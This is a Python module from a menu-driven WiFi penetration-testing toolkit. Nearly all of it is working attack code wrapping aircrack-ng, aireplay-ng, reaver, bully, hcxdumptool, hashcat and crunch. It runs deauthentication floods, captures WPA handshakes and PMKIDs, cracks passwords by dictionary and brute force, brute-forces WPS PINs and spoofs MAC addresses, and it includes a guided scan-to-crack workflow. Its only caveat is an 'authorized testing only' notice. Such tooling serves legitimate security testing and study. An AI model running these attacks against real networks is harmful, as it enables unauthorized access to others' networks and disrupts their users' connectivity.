# coding: utf-8
"""Menu actions: each wraps one external wireless tool or workflow."""

import os
import shlex
import subprocess

from . import config, report
from .config import GREEN, RED, YELLOW, RESET, ROCKYOU, CHARSETS
from .ui import (
    ask, ask_int, ask_nonempty, clear, ensure_tools, log_result, pause, run,
)


def start_monitor():
    interface = ask_nonempty("\nEnter the interface (e.g. wlan0): ")
    iface = shlex.quote(interface)
    run("airmon-ng start {} && airmon-ng check kill".format(iface))


def stop_monitor():
    interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
    iface = shlex.quote(interface)
    run("airmon-ng stop {} && service network-manager restart".format(iface))


def scan_networks():
    interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
    print("When done press CTRL+C")
    run("sleep 2")
    run("airodump-ng {}".format(shlex.quote(interface)))


def get_handshake():
    interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
    print("\nWhen done press CTRL+C")
    print("Note: do not attack a network whose Data is ZERO (you waste time)")
    print("Tip: press 's' in airodump to sort networks")
    run("sleep 3")
    run("airodump-ng {}".format(shlex.quote(interface)))

    bssid = ask_nonempty("\nEnter the BSSID of the target: ")
    channel = ask_int("Enter the channel of the network: ", minimum=1)
    path = ask_nonempty("Enter the path of the output file: ")
    dist = ask_int(
        "Enter the number of packets [1-10000] (0 for unlimited): ",
        minimum=0, maximum=10000,
    )

    order = (
        "airodump-ng {iface} --bssid {bssid} -c {ch} -w {path} | "
        "xterm -e aireplay-ng -0 {dist} -a {bssid} {iface}"
    ).format(
        iface=shlex.quote(interface),
        bssid=shlex.quote(bssid),
        ch=channel,
        path=shlex.quote(path),
        dist=dist,
    )
    run(order)


def install_tools():
    tools = {
        "1": ("aircrack-ng", "aircrack-ng"),
        "2": ("Asleap", "asleap"),
        "3": ("Bluelog", "bluelog"),
        "4": ("BlueMaho", "bluemaho"),
        "5": ("Bluepot", "bluepot"),
        "6": ("BlueRanger", "blueranger"),
        "7": ("Bluesnarfer", "bluesnarfer"),
        "8": ("Bully", "bully"),
        "9": ("coWPAtty", "cowpatty"),
        "10": ("crackle", "crackle"),
        "11": ("eapmd5pass", "eapmd5pass"),
        "12": ("Fern Wifi Cracker", "fern-wifi-cracker"),
        "13": ("Ghost Phisher", "ghost-phisher"),
        "14": ("GISKismet", "giskismet"),
        "16": ("Wifite", "wifite"),
        "17": ("kalibrate-rtl", "kalibrate-rtl"),
        "18": ("KillerBee", "killerbee"),
        "19": ("Kismet", "kismet"),
        "20": ("mdk3", "mdk3"),
        "21": ("mfcuk", "mfcuk"),
        "22": ("mfoc", "mfoc"),
        "23": ("mfterm", "mfterm"),
        "24": ("Multimon-NG", "multimon-ng"),
        "25": ("PixieWPS", "pixiewps"),
        "26": ("Reaver", "reaver"),
        "27": ("redfang", "redfang"),
        "28": ("RTLSDR Scanner", "rtlsdr-scanner"),
        "29": ("Spooftooph", "spooftooph"),
        "30": ("Wifi Honey", "wifi-honey"),
        "31": ("gr-scan", "gr-scan"),
    }
    while True:
        clear()
        print("""
 1) Aircrack-ng        12) Fern Wifi Cracker   24) Multimon-NG
 2) Asleap             13) Ghost Phisher       25) PixieWPS
 3) Bluelog            14) GISKismet           26) Reaver
 4) BlueMaho           16) Wifite              27) redfang
 5) Bluepot            17) kalibrate-rtl       28) RTLSDR Scanner
 6) BlueRanger         18) KillerBee           29) Spooftooph
 7) Bluesnarfer        19) Kismet              30) Wifi Honey
 8) Bully              20) mdk3                31) gr-scan
 9) coWPAtty           21) mfcuk               90) airgeddon
10) crackle            22) mfoc                91) wifite v2
11) eapmd5pass         23) mfterm

 0) Install all wireless tools
32) Back to main menu
""")
        choice = ask("Enter the number of the tool: >>> ")
        if choice == "32":
            return
        if choice == "0":
            run("apt-get install -y aircrack-ng asleap bluelog blueranger "
                "bluesnarfer bully cowpatty crackle eapmd5pass "
                "fern-wifi-cracker ghost-phisher giskismet gqrx kalibrate-rtl "
                "killerbee kismet mdk3 mfcuk mfoc mfterm multimon-ng pixiewps "
                "reaver redfang spooftooph wifi-honey wifitap wifite")
            pause()
        elif choice == "90":
            run("apt-get install -y git && "
                "git clone https://github.com/v1s1t0r1sh3r3/airgeddon.git")
            pause()
        elif choice == "91":
            run("apt-get install -y git && "
                "git clone https://github.com/derv82/wifite2.git")
            pause()
        elif choice in tools:
            _, pkg = tools[choice]
            run("apt-get update && apt-get install -y {}".format(shlex.quote(pkg)))
            pause()
        else:
            print(RED + "Not found" + RESET)
            pause()


def crack_with_rockyou():
    if not os.path.exists(ROCKYOU):
        if os.path.exists(ROCKYOU + ".gz"):
            print("Decompressing rockyou.txt.gz ...")
            run("gzip -d {}".format(shlex.quote(ROCKYOU + ".gz")))
        else:
            print(RED + "rockyou.txt not found at %s" % ROCKYOU + RESET)
            pause()
            return
    path = ask_nonempty("\nEnter the path of the handshake file: ")
    print("\nTo exit press CTRL+C")
    run("aircrack-ng {} -w {}".format(shlex.quote(path), shlex.quote(ROCKYOU)))
    log_result("aircrack rockyou attempt on %s" % path)
    pause()


def crack_with_wordlist():
    path = ask_nonempty("\nEnter the path of the handshake file: ")
    wordlist = ask_nonempty("Enter the path of the wordlist: ")
    run("aircrack-ng {} -w {}".format(shlex.quote(path), shlex.quote(wordlist)))
    log_result("aircrack wordlist attempt on %s (wordlist %s)" % (path, wordlist))
    pause()


def crack_without_wordlist():
    essid = ask_nonempty(
        "\nEnter the ESSID of the network (exact name): ")
    path = ask_nonempty("Enter the path of the handshake file: ")
    mini = ask_int("Enter the minimum password length (8-64): ", 1, 64)
    maxi = ask_int("Enter the maximum password length (8-64): ", mini, 64)

    print("""
---------------------------------------------------------------------------
(1)  Lowercase            (2)  Uppercase          (3)  Numeric
(4)  Symbols              (5)  Lower+Upper        (6)  Lower+Numeric
(7)  Upper+Numeric        (8)  Symbol+Numeric     (9)  Lower+Upper+Numeric
(10) Lower+Upper+Symbol   (11) All of the above   (12) Your own characters
---------------------------------------------------------------------------
Cracking can take hours, days, weeks or months and the generated wordlist
may be huge (hundreds of TB). Be patient.
""")
    choice = ask("Enter your choice here: ")
    if choice not in CHARSETS:
        print(RED + "\nNot found" + RESET)
        pause()
        return

    label, charset = CHARSETS[choice]
    if charset is None:  # option 12
        charset = ask_nonempty("Enter your own characters: ")

    order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(
        mini, maxi, shlex.quote(charset),
        shlex.quote(path), shlex.quote(essid),
    )
    run(order)
    print("Copy the password and close the tool")
    pause()


def create_wordlist():
    mini = ask_int("\nEnter the minimum password length (8-64): ", 1, 64)
    maxi = ask_int("Enter the maximum password length (8-64): ", mini, 64)
    path = ask_nonempty("Enter the path of the output file: ")
    chars = ask_nonempty("Enter the characters the password can contain: ")
    run("crunch {} {} {} -o {}".format(
        mini, maxi, shlex.quote(chars), shlex.quote(path)))
    print("The wordlist is saved in >>>>> {}".format(path))
    pause()


def wps_attacks():
    clear()
    print("""
1) Reaver
2) Bully
3) wifite (Recommended)
4) PixieWps

0) Back to Main Menu
""")
    print("An external WiFi adapter is required.")
    attack = ask("Choose the kind of attack: ")

    if attack == "1":
        interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
        bssid = ask_nonempty("Enter the BSSID of the network: ")
        run("reaver -i {} -b {} -vv".format(
            shlex.quote(interface), shlex.quote(bssid)))
    elif attack == "2":
        interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
        bssid = ask_nonempty("Enter the BSSID of the network: ")
        channel = ask_int("Enter the channel of the network: ", minimum=1)
        run("bully -b {} -c {} --pixiewps {}".format(
            shlex.quote(bssid), channel, shlex.quote(interface)))
    elif attack == "3":
        run("wifite")
    elif attack == "4":
        interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
        bssid = ask_nonempty("Enter the BSSID of the network: ")
        run("reaver -i {} -b {} -K".format(
            shlex.quote(interface), shlex.quote(bssid)))
    elif attack == "0":
        return
    else:
        print(RED + "Not found" + RESET)
        pause()


def scan_wps():
    interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
    run("airodump-ng --wps {}".format(shlex.quote(interface)))
    pause()


def verify_handshake():
    """Check whether a capture file actually contains a WPA handshake."""
    if not ensure_tools("aircrack-ng"):
        return
    path = ask_nonempty("\nEnter the path of the capture (.cap/.pcap) file: ")
    if not os.path.exists(path):
        print(RED + "[!] File not found: %s" % path + RESET)
        pause()
        return

    print("\nChecking for a valid handshake ...\n")
    try:
        proc = subprocess.run(
            ["aircrack-ng", path],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, timeout=120,
        )
        output = proc.stdout
    except (subprocess.SubprocessError, OSError) as exc:
        print(RED + "[!] aircrack-ng failed: %s" % exc + RESET)
        pause()
        return

    # aircrack-ng marks networks with a usable handshake as "(1 handshake)".
    has_handshake = "1 handshake" in output or "handshake)" in output
    print(output)
    if has_handshake:
        print(GREEN + "[+] Valid handshake found. Ready to crack." + RESET)
        log_result("Handshake verified OK in %s" % path)
    else:
        print(YELLOW + "[!] No usable handshake detected. "
              "Capture again (menu 4)." + RESET)
        log_result("Handshake MISSING in %s" % path)
    pause()


def crack_with_hashcat():
    """Convert a capture to hc22000 and crack it on GPU with hashcat (mode 22000)."""
    if not ensure_tools("hashcat", "hcxpcapngtool"):
        return

    cap = ask_nonempty("\nEnter the path of the capture (.cap/.pcap) file: ")
    if not os.path.exists(cap):
        print(RED + "[!] File not found: %s" % cap + RESET)
        pause()
        return

    default = ROCKYOU if os.path.exists(ROCKYOU) else ""
    prompt = "Enter the wordlist path"
    if default:
        prompt += " [Enter = %s]" % default
    prompt += ": "
    wordlist = ask(prompt) or default
    if not wordlist:
        print(RED + "[!] No wordlist given." + RESET)
        pause()
        return
    if not os.path.exists(wordlist):
        print(RED + "[!] Wordlist not found: %s" % wordlist + RESET)
        pause()
        return

    base = os.path.splitext(cap)[0]
    hcfile = base + ".hc22000"
    outfile = base + ".cracked"

    print("\nConverting %s -> %s ..." % (cap, hcfile))
    rc = run("hcxpcapngtool -o {} {}".format(
        shlex.quote(hcfile), shlex.quote(cap)))
    if rc != 0 or not os.path.exists(hcfile):
        print(RED + "[!] Conversion failed (no PMKID/EAPOL in capture?)." + RESET)
        log_result("hashcat conversion FAILED for %s" % cap)
        pause()
        return

    print(GREEN + "\n[+] Starting hashcat (mode 22000). "
          "Press 'q' in hashcat to quit.\n" + RESET)
    run("hashcat -m 22000 {} {} --outfile {}".format(
        shlex.quote(hcfile), shlex.quote(wordlist), shlex.quote(outfile)))

    # hashcat writes recovered keys to the outfile, one per line.
    if os.path.exists(outfile) and os.path.getsize(outfile) > 0:
        with open(outfile, encoding="utf-8", errors="replace") as fh:
            found = fh.read().strip()
        print(GREEN + "\n[+] Password(s) recovered:\n" + found + RESET)
        log_result("hashcat CRACKED %s -> %s" % (cap, found))
    else:
        print(YELLOW + "\n[!] No password recovered with this wordlist." + RESET)
        log_result("hashcat no result for %s (wordlist %s)" % (cap, wordlist))
    pause()


def deauth_attack():
    """Send deauthentication frames with aireplay-ng.

    Leaving the client blank broadcasts the deauth to every client on the AP.
    """
    if not ensure_tools("aireplay-ng"):
        return
    interface = ask_nonempty("\nEnter the monitor interface (e.g. wlan0mon): ")
    bssid = ask_nonempty("Enter the BSSID of the target AP: ")
    client = ask("Enter a client MAC to target (blank = all clients): ")
    count = ask_int(
        "Number of deauth packets (0 = continuous until CTRL+C): ",
        minimum=0,
    )

    cmd = "aireplay-ng -0 {} -a {}".format(count, shlex.quote(bssid))
    if client:
        cmd += " -c {}".format(shlex.quote(client))
    cmd += " {}".format(shlex.quote(interface))

    print("\nSending deauth frames. Press CTRL+C to stop.\n")
    run(cmd)
    log_result("deauth on %s (client=%s, count=%s)"
               % (bssid, client or "broadcast", count))
    pause()


def pmkid_attack():
    """Capture a PMKID with hcxdumptool; crack it later with hashcat (menu 13).

    PMKID is a clientless attack: no handshake capture (and therefore no
    deauth) is needed, only a single frame from the AP.
    """
    if not ensure_tools("hcxdumptool"):
        return
    interface = ask_nonempty("\nEnter the monitor interface (e.g. wlan0mon): ")
    out = ask_nonempty("Enter the output file path (e.g. pmkid.pcapng): ")
    bssid = ask("Target BSSID to filter (blank = capture all APs): ")

    cmd = "hcxdumptool -i {} -o {} --enable_status=1".format(
        shlex.quote(interface), shlex.quote(out))
    if bssid:
        cmd += " --filterlist_ap={} --filtermode=2".format(shlex.quote(bssid))

    print("\nCapturing PMKID. Press CTRL+C when a PMKID is reported.")
    print("Note: hcxdumptool options vary by version; adjust if it errors.\n")
    run(cmd)
    log_result("PMKID capture to %s (bssid=%s)" % (out, bssid or "all"))
    print(GREEN + "\n[+] Saved to %s. Crack it with menu 13 (hashcat)." % out
          + RESET)
    pause()


def scan_and_save():
    """Scan networks with airodump-ng and save the results to CSV files."""
    if not ensure_tools("airodump-ng"):
        return
    interface = ask_nonempty("\nEnter the monitor interface (e.g. wlan0mon): ")
    prefix = ask_nonempty("Enter the output file prefix (e.g. scan): ")

    print("\nScanning and saving. Press CTRL+C to stop.\n")
    run("sleep 2")
    run("airodump-ng {} -w {} --output-format csv".format(
        shlex.quote(interface), shlex.quote(prefix)))
    log_result("scan saved with prefix %s" % prefix)
    print(GREEN + "\n[+] Results saved as %s-01.csv (and similar)." % prefix
          + RESET)
    pause()


def show_scan_results():
    """Parse an airodump-ng CSV dump and print APs sorted by signal."""
    path = ask_nonempty(
        "\nEnter the path of the airodump CSV (e.g. scan-01.csv): ")
    if not os.path.exists(path):
        print(RED + "[!] File not found: %s" % path + RESET)
        pause()
        return
    try:
        with open(path, encoding="utf-8", errors="replace") as fh:
            text = fh.read()
    except OSError as exc:
        print(RED + "[!] Could not read file: %s" % exc + RESET)
        pause()
        return

    aps = report.sort_by_power(report.parse_airodump_csv(text))
    print()
    print(report.format_ap_table(aps))
    print(GREEN + "\n[+] %d access point(s) found." % len(aps) + RESET)
    pause()


def generate_report():
    """Summarize results.log into a readable session report and save it."""
    if not os.path.exists(config.LOG_FILE):
        print(YELLOW + "[!] No results log yet at %s" % config.LOG_FILE + RESET)
        pause()
        return
    with open(config.LOG_FILE, encoding="utf-8", errors="replace") as fh:
        summary = report.summarize_log(fh.readlines())

    text = report.format_report(summary)
    print("\n" + text)

    out = os.path.join(config.PROJECT_ROOT, "report.txt")
    try:
        with open(out, "w", encoding="utf-8") as fh:
            fh.write(text + "\n")
        print(GREEN + "\n[+] Report saved to %s" % out + RESET)
    except OSError as exc:
        print(RED + "[!] Could not save report: %s" % exc + RESET)
    pause()


def wps_pin_dictionary():
    """Try a list of WPS PINs against an AP with reaver, one PIN at a time."""
    if not ensure_tools("reaver"):
        return
    interface = ask_nonempty("\nEnter the monitor interface (e.g. wlan0mon): ")
    bssid = ask_nonempty("Enter the BSSID of the target AP: ")
    pinfile = ask_nonempty("Enter the path of the PIN list file: ")
    if not os.path.exists(pinfile):
        print(RED + "[!] File not found: %s" % pinfile + RESET)
        pause()
        return
    with open(pinfile, encoding="utf-8", errors="replace") as fh:
        pins = report.parse_pin_list(fh.read())
    if not pins:
        print(RED + "[!] No valid PINs found in %s" % pinfile + RESET)
        pause()
        return

    print(GREEN + "\n[+] Loaded %d PIN(s). Press CTRL+C to stop early.\n"
          % len(pins) + RESET)
    for index, pin in enumerate(pins, 1):
        print(YELLOW + "[%d/%d] Trying PIN %s ..." % (index, len(pins), pin)
              + RESET)
        rc = run("reaver -i {} -b {} -p {} -vv".format(
            shlex.quote(interface), shlex.quote(bssid), shlex.quote(pin)))
        # reaver exits 0 when it recovers the PSK; keep going otherwise.
        if rc == 0:
            print(GREEN + "[+] reaver reported success with PIN %s" % pin
                  + RESET)
            log_result("WPS PIN success %s on %s" % (pin, bssid))
            pause()
            return
    print(YELLOW + "\n[!] No PIN from the list succeeded." + RESET)
    log_result("WPS PIN dictionary exhausted on %s (%d pins)"
               % (bssid, len(pins)))
    pause()


def guided_attack():
    """Guided WPA workflow: scan -> pick target -> capture -> verify -> crack."""
    if not ensure_tools("airodump-ng", "aireplay-ng", "aircrack-ng"):
        return
    interface = ask_nonempty("\nEnter the monitor interface (e.g. wlan0mon): ")

    # Step 1: scan and save to a CSV we can parse.
    prefix = os.path.join(config.PROJECT_ROOT, "guided_scan")
    print("\n[1/5] Scanning. Press CTRL+C when you see the target.\n")
    run("sleep 2")
    run("airodump-ng {} -w {} --output-format csv".format(
        shlex.quote(interface), shlex.quote(prefix)))

    csv_path = prefix + "-01.csv"
    if not os.path.exists(csv_path):
        print(RED + "[!] Scan produced no CSV (%s)." % csv_path + RESET)
        pause()
        return
    with open(csv_path, encoding="utf-8", errors="replace") as fh:
        aps = report.sort_by_power(report.parse_airodump_csv(fh.read()))
    if not aps:
        print(RED + "[!] No access points found in the scan." + RESET)
        pause()
        return

    # Step 2: show the parsed results and let the user pick a target.
    print("\n[2/5] Networks found (strongest first):\n")
    for i, ap in enumerate(aps, 1):
        print("  %2d) %-19s ch%-3s %-6s %sdBm  %s" % (
            i, ap["bssid"], ap["channel"], ap["privacy"],
            ap["power"], ap["essid"] or "<hidden>"))
    pick = ask_int("\nPick a target number: ", 1, len(aps))
    target = aps[pick - 1]
    bssid = target["bssid"]
    channel = target["channel"]

    # Step 3: capture a handshake with a deauth to speed it up.
    cap_prefix = os.path.join(config.PROJECT_ROOT, "guided_handshake")
    print("\n[3/5] Capturing handshake for %s. Press CTRL+C once captured.\n"
          % bssid)
    run("sleep 2")
    run(("airodump-ng {iface} --bssid {bssid} -c {ch} -w {out} | "
         "xterm -e aireplay-ng -0 5 -a {bssid} {iface}").format(
        iface=shlex.quote(interface), bssid=shlex.quote(bssid),
        ch=shlex.quote(str(channel)), out=shlex.quote(cap_prefix)))

    cap_file = cap_prefix + "-01.cap"
    if not os.path.exists(cap_file):
        print(RED + "[!] No capture file (%s)." % cap_file + RESET)
        pause()
        return

    # Step 4: verify the handshake is usable.
    print("\n[4/5] Verifying the capture ...\n")
    try:
        proc = subprocess.run(
            ["aircrack-ng", cap_file],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, timeout=120,
        )
        ok = "1 handshake" in proc.stdout or "handshake)" in proc.stdout
    except (subprocess.SubprocessError, OSError) as exc:
        print(RED + "[!] Verification failed: %s" % exc + RESET)
        pause()
        return
    if not ok:
        print(YELLOW + "[!] No usable handshake captured. Try again." + RESET)
        log_result("guided: handshake MISSING for %s" % bssid)
        pause()
        return
    print(GREEN + "[+] Handshake looks good." + RESET)

    # Step 5: crack it with rockyou if available.
    if not os.path.exists(ROCKYOU):
        print(YELLOW + "\n[5/5] rockyou.txt not found; capture saved at %s. "
              "Crack it with menu 6/7/13." % cap_file + RESET)
        log_result("guided: handshake OK for %s, saved %s" % (bssid, cap_file))
        pause()
        return
    print("\n[5/5] Cracking with rockyou.txt. Press CTRL+C to stop.\n")
    run("aircrack-ng {} -w {}".format(
        shlex.quote(cap_file), shlex.quote(ROCKYOU)))
    log_result("guided: rockyou crack attempt on %s (%s)" % (bssid, cap_file))
    pause()


def change_mac():
    """Change the MAC address of an interface with macchanger."""
    if not ensure_tools("macchanger"):
        return
    interface = ask_nonempty("\nEnter the interface (e.g. wlan0): ")
    iface = shlex.quote(interface)
    print("""
1) Random MAC
2) Specific MAC
3) Restore permanent (hardware) MAC

0) Back
""")
    choice = ask("Choose: ")
    if choice == "1":
        run("ifconfig {i} down && macchanger -r {i} && ifconfig {i} up"
            .format(i=iface))
        log_result("MAC randomised on %s" % interface)
    elif choice == "2":
        while True:
            mac = ask_nonempty("Enter the new MAC (aa:bb:cc:dd:ee:ff): ")
            if report.is_valid_mac(mac):
                break
            print(RED + "[!] Invalid MAC format." + RESET)
        run("ifconfig {i} down && macchanger -m {m} {i} && ifconfig {i} up"
            .format(i=iface, m=shlex.quote(mac)))
        log_result("MAC set to %s on %s" % (mac, interface))
    elif choice == "3":
        run("ifconfig {i} down && macchanger -p {i} && ifconfig {i} up"
            .format(i=iface))
        log_result("MAC restored on %s" % interface)
    elif choice == "0":
        return
    else:
        print(RED + "Not found" + RESET)
    pause()


def about():
    clear()
    print("""
Wifi-Hacking - a menu-driven WiFi penetration-testing toolkit.

Original author: Ankit Kanojiya
For authorized penetration testing and educational use only.
""")
    pause()
